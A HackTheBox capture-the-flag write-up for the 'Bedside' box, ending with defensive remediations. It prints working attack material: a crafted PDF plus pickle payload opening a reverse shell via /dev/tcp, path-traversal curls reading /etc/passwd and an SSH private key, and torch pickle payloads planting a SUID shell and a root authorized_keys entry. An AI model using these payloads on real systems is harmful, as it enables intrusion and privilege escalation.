# Bedside — HackTheBox Writeup

**Difficulty:** Medium · **Season:** 11 (Seasonal)

Before diving in — shoutout to my friend **curiousnomad**. This was my first seasonal box, and it happened to be medium as well, so she stuck around through all my ranting and enumeration on this one. She deserves the credit.

---

## Recon

Started with the usual nmap scan — two open ports: `22` and `80`.

Visiting the site redirected to `bedside.htb`, landing on what looked like a healthcare/hospital-style landing page. Nothing obviously interesting on the surface, so it was time to enumerate.

Ran directory brute-forcing and subdomain brute-forcing in parallel, while reading the page source and checking dev tools on the side:

```bash
gobuster dir -u http://bedside.htb -w /usr/share/dirb/wordlists/common.txt

ffuf -u http://10.129.42.208 -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt \
  -H "HOST:FUZZ.bedside.htb" > bedside.htb.fuzz
```

Gobuster's output is short enough to read straight from stdout; ffuf's is noisy, so that got piped to a file to review separately.

Every fuzzed subdomain redirected back to `bedside.htb` (301) — except one, which returned a `200`:

```
research.bedside.htb
```

Added it to `/etc/hosts` and opened it up.

---

## Foothold — File Upload on research.bedside.htb

The subdomain exposed a file upload feature. First instinct: try to get a web shell in.

Uploaded a `.php` file renamed to `.jpg`, intercepted it in Burp, flipped the extension back to `.php` and set `Content-Type: application/x-httpd-php`, then forwarded it.

Response:

```
Invalid file type. Allowed: jpeg, jpg, png, bmp, tiff, dcm, pdf, gz, zip
```

Server-side validation looked solid at first glance. Testing each allowed extension individually:

| Extension | Result |
|---|---|
| `.pdf` | MIME type mismatch . Unable to upload file to destination /var/www/research.bedside.htb/uploads|
| `.jpeg` / `.jpg`, `.png`, `.bmp`, `.tiff` | All gave the same as .pdf |
| `.dcm` | **Uploaded successfully** |
| `.zip` | Uploaded (same behavior as `.dcm`) |

Uploading a plain PHP file with `Content-Type: application/x-php` but a `.dcm` extension also went through — the check was extension-based, not real content verification.

Accessing the uploaded `.dcm` file just triggered a download, no execution. So the extension bypass alone wasn't the win — needed to figure out what actually *processes* these files.

### Fingerprinting the backend

Wasn't sure the site even ran PHP — nothing in the source confirmed it. Checked directly:

```bash
curl -I http://research.bedside.htb/
```

```
HTTP/1.1 200 OK
Server: Apache/2.4.68 (Debian)
X-Powered-By: pdfminer.six
Content-Type: text/html; charset=UTF-8
```

`X-Powered-By: pdfminer.six` — that's the actual attack surface. `pdfminer.six` has a public advisory, **CVE-2025-64512** ([GHSA-wf5f-4jwr-ppcp](https://github.com/pdfminer/pdfminer.six/security/advisories/GHSA-wf5f-4jwr-ppcp)), exploitable via a crafted PDF paired with a `.pickle.gz` file to achieve code execution.

### Exploiting CVE-2025-64512

Crafted a malicious PDF pointing at the known upload path (`/var/www/research.bedside.htb/uploads`), paired with a `.pickle.gz` payload that called back to a listener.

Here are the files, I will not be accountable for any unauthorized use of these files:
Create a .pdf file and open with a text editor, paste:


  %PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj

2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj

3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj

4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(Normal PDF) Tj
ET
endstream
endobj

5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /NormalFont-Identity-H
/Encoding /#2Fvar#2Fwww#2Fresearch.bedside.htb#2Fuploads#2FNormal
/DescendantFonts [6 0 R]
>>
endobj

6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /NormalFont
/CIDSystemInfo
<<
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj

7 0 obj
<<
/Type /FontDescriptor
/FontName /NormalFont
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj

xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF


Run this python script:
'''
#!/usr/bin/env python3
import pickle
import gzip

class EvilPayload:
    def __reduce__(self):
        cmd = "bash -c 'bash -i >& /dev/tcp/IP_ADDR/4444 0>&1'"
        return (__import__('os').system, (cmd,))

with gzip.open('Normal.pickle.gz', 'wb') as f:
    pickle.dump(EvilPayload(), f)
'''

And a .pickle.gz file will be created, set up a listener on port 4444 upload both files (.gz first before .pdf) and wait for the shell to pop.
      
That landed a shell in `/app`, which contained:

- `requirements.txt` → `pdfminer.six==20250506`
- `pdf_watcher.py` — a watcher script polling `UPLOAD_DIR` for `*.pdf`, running `pdf2txt.py` against each and dumping output to `/datastore/staging`

---

## Landing in a Container

A few signs gave away that the shell was inside a container:

1. A `.dockerenv` file at `/`
2. Common Linux tools missing entirely: `ifconfig`, `man`, `ps`, `ss`, `sudo`, `mysql`, `fdisk`, `ip`
3. Randomly-named files in `/datastore/staging/` — UUID-style filenames, output of the PDF watcher

`mount`, `umount`, and `su` were present, though.

Checked SUID binaries:

```
/usr/bin/chfn
/usr/bin/su
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/passwd
```

Nothing immediately exploitable there. Checked files owned by the current user (`datawrangler`):

```
/home/datawrangler/*
/tmp/portscan.sh
/datastore/staging/*.txt   (many)
/datastore/logs
/datastore/raw
/datastore/checkpoints
/datastore/models
```

`/tmp/portscan.sh` turned out to be a simple TCP connect scanner using `/dev/tcp`. Ran it against `127.0.0.1` to check for services only reachable internally — surfaced port **3000**.

Connected with a basic reverse-shell one-liner over that port to look around:

```bash
bash -c 'bash -i >& /dev/tcp/127.0.0.1/3000 0>&1'
```

---

## Host Pivot — esm.sh LFI (CVE-2025-59341)

```bash
curl -I http://127.0.0.1:3000/
```

The response and HTML identified a small React "Image Viewer" app for the clinic, served through **esm.sh** — a "nobuild" ES module dev server. The footer gave it away directly: a note about unchecking "Disable cache" for a better dev experience — clearly dev tooling that shouldn't have been reachable.

esm.sh has a known path-traversal CVE family (**CVE-2025-59341**, CVE-2025-59342, and follow-ups CVE-2026-44593/44594). Tested the LFI primitive directly:

```bash
curl -s --path-as-is 'http://127.0.0.1:3000/pr/x/y@99/../../../../../../../../etc/passwd?raw=1&module=1'
```

Full `/etc/passwd` came back — and it wasn't a minimal container image. It had `sshd`, `systemd-network`, `systemd-timesync`, `polkitd`, `_laurel` (auditd/laurel), plus a user `developer` (uid 1000) . That confirmed the esm.sh service and the original container foothold shared the same underlying host.

With host-level file read, went straight for SSH keys:

```bash
curl -s --path-as-is '.../home/developer/.ssh/id_rsa?raw=1&module=1'   # -> full private key
```

`developer`'s private key came back in full. 

Used the recovered key to SSH directly into the host (not the container):

```bash
cat > /tmp/dev_id_rsa << 'EOF'      
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAAAAAJj05ixK9OYs
SgAAAAtzc2gtZWQyNTUxOQAAACAif7DtVQ9X236vlEhd0VzSJ0ZJVzyrwAb7zT5IOZotAA
AAAEBySF+9afvOfxLBTbYWcyNm7zOrsXrKdvfkg/vvFZaiwiJ/sO1VD1fbfq+USF3RXNIn
RklXPKvABvvNPkg5mi0AAAAAEWRldmVsb3BlckBiZWRzaWRlAQIDBA==
-----END OPENSSH PRIVATE KEY-----
EOF
chmod 600 dev_id_rsa
ssh -i /tmp/dev_id_rsa developer@bedside.htb
```



That dropped a shell on the actual host as `developer`. **User flag obtained.**

---

## Privilege Escalation

Enumeration from here took a while and hit several dead ends before landing on the real path.

**Dead ends ruled out:**
- No password known for `developer`, so `sudo -l` initially seemed pointless and interactive `sudo` was blocked
- `crontab -e` and `systemctl list-timers` showed nothing unusual — all standard system timers
- systemd unit hijacking wasn't viable — relevant units were masked / symlinked to `/dev/null`
- `sudo` was confirmed vulnerable to **CVE-2025-32463**, but exploitation requires a PAM password prompt — dead end without `developer`'s password
- `developer` is only in the `developer` and `users` groups — not `docker`, despite `docker.sock` being present
- A local port scan (run as `developer` on the host, not the container) found two ports that turned out to be scanner artifacts — one shifted between runs and was a self-connect from the scanner, the other (`43259`) returned a 404 but led nowhere further

The actual key was almost missed: **`sudo -l` was never run early on**, purely because no password was known. That assumption should never be skipped — a NOPASSWD rule doesn't care whether you know the password.

```bash
sudo -l
```

```
(ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

`/opt/trainer/bedside_trainer.py` was root-owned but world-readable. Reading it showed it used **MONAI** to process files from `/datastore`, consistent with an AI training pipeline.

```bash
pip freeze | grep monai
# monai==1.5.0
```

MONAI 1.5.0 is vulnerable to **CVE-2025-58756** — no public PoC available, so this one was exploited manually.

### Building the exploit

The script expected a file to exist in `/datastore/staging`. Opened a second shell as `datawrangler` (which has access to `/datastore`) and dropped a dummy image there:

```bash
python3 -c "from PIL import Image; Image.new('L',(8,8)).save('x.png')"
```

First attempt — a pickle payload via `torch.save` that copied and `chmod`'d a SUID bash binary:

```python
import torch, os

class Payload:
    def __reduce__(self):
        cmd = "cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash"
        return (os.system, (cmd,))

torch.save({"model": Payload(), "optimizer": Payload(), "epoch": 1},
           "checkpoint_epoch_9999.pt")
```

Transferred it to the target, dropped it in `/datastore/checkpoints`, ran the sudo command as `developer`:

```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
/tmp/rootbash -p
```

That didn't produce a working root shell. Pivoted to a more reliable approach — overwrite `root`'s `authorized_keys` instead:

```bash
ssh-keygen -t ed25519 -f ~/bedside_root -N ""
cat ~/bedside_root.pub
```

```python
import torch, os

PUBKEY = "<generated public key>"

class Payload:
    def __reduce__(self):
        cmd = (
            "mkdir -p /root/.ssh && "
            f"echo '{PUBKEY}' >> /root/.ssh/authorized_keys && "
            "chmod 700 /root/.ssh && chmod 600 /root/.ssh/authorized_keys"
        )
        return (os.system, (cmd,))

torch.save({"model": Payload(), "optimizer": Payload(), "epoch": 1},
           "/tmp/checkpoint_epoch_9999.pt")
```

Dropped the resulting checkpoint into `/datastore/checkpoints`, ran the sudo command again as `developer`, then in a separate session:

```bash
ssh -i ~/bedside_root root@bedside.htb
```

Root shell. **Root flag obtained. Bedside solved.**

---

## Suggestions & Remediations

Going through this box vector by vector, here's what I'd flag for a defensive writeup:

**1. Subdomain enumeration exposing `research.bedside.htb`**
A research/staging subdomain existing isn't inherently the problem — the issue is it carried production-grade risk (file upload → code execution) without production-grade hardening. If a subdomain isn't meant for public discovery, don't rely on obscurity: put it behind auth, an allowlist, or a VPN, or hold it to the same security bar as the main site.

**2. Extension-based upload filtering**
Validation checked extension and did a MIME-mismatch heuristic, but never verified actual file content. DICOM specifically needs to be validated against the DICOM spec itself — magic bytes, real parsing — not just "does the extension say `.dcm`."

**3. pdfminer.six exploitation (CVE-2025-64512)**
A file-parsing library with a known CVE, processing untrusted user-uploaded input, with no isolation around that processing step. The fix isn't just patching — any library that touches attacker-controlled uploads is a prime RCE target and needs to run in a tightly sandboxed context: least-privilege container, no outbound network, read-only filesystem, so an unpatched CVE doesn't turn into a shell with real reach.

**4. Internal port left open with an unauthenticated dev server (esm.sh on :3000)**
This was dev tooling left running in a production-adjacent environment — the app's own footer referenced dev-experience settings, a clear sign it was never meant to be exposed. Dev servers should stay bound to a loopback only the developer's own session can reach, and definitely shouldn't share a container/network context with anything processing untrusted uploads.

**5. esm.sh path traversal / LFI (CVE-2025-59341 family)**
Another outdated-dependency-with-a-public-CVE story. Same fix category as #3: patch cadence, plus scoping the tool's filesystem view to only what it needs (chroot/jail/read-only mounts) so a traversal bug can't walk all the way to `/etc/passwd` and SSH keys.

**6. Readable SSH private key for a non-root user**
The exploited process ran as the same uid (1000) as the key owner, so file permissions alone didn't stop the read. Standard `600` permissions on private keys are necessary but not sufficient if the compromised process runs as the same uid as the key's owner — the deeper fix is tightening what that uid can reach in the first place.

**7. Passwordless sudo on a world-readable, vulnerable script**
NOPASSWD sudo for a specific script is a common automation pattern, but pairing it with a world-readable script (so anyone can audit it for weaknesses) and an outdated, vulnerable ML library turns it into a real path to root. `sudo -l` should be one of the earliest enumeration steps, password known or not — and from the defense side, any sudo rule needs its target binary/script held to the same patch discipline and review as anything actually running as root.

**8. No integrity checking on files fed into a root-run training pipeline**
Worth naming as a pattern rather than a one-off: this box had two separate pickle-based deserialization bugs — `pdfminer`'s handling at the very start, and MONAI/`torch.load` at the very end. That's a systemic reliance on Python's insecure-by-design pickle format for untrusted data. The real fix is architectural: never deserialize untrusted or externally-writable data with `pickle`/`torch.load` in a privileged context. Safer formats exist (`safetensors` for ML checkpoints, JSON/protobuf for structured data), and if a root-run pipeline must consume files from a shared writable directory, those files need cryptographic signing/verification before a privileged process ever touches them.

---

Solved it in the end — and thanks again to curiousnomad for putting up with all the ranting along the way. 🎤⬇️
